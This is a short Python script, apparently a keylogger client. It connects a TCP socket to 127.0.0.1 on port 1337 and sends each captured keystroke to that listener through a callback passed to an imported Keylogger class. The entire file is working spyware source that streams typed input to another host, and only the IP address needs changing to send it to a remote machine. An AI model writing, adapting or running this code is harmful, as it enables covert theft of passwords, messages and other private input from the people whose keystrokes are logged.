import socket

from keylogger import Keylogger

soc = None

def create_client(ip = "127.0.0.1",port = 1337):
    client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)  # Create TCP Socket object
    client_socket.connect((ip, port))
    print("Client connected")
    return client_socket

def callback(event):
    button = event.name
    if button == "space":
        button = " "
    elif button == "enter":
        button = "\n"
    if soc:
        soc.sendall(button.encode())
    

if __name__ == "__main__":
    soc = create_client()
    Keylogger_obj = Keylogger(func=callback)
    Keylogger_obj.start_log()
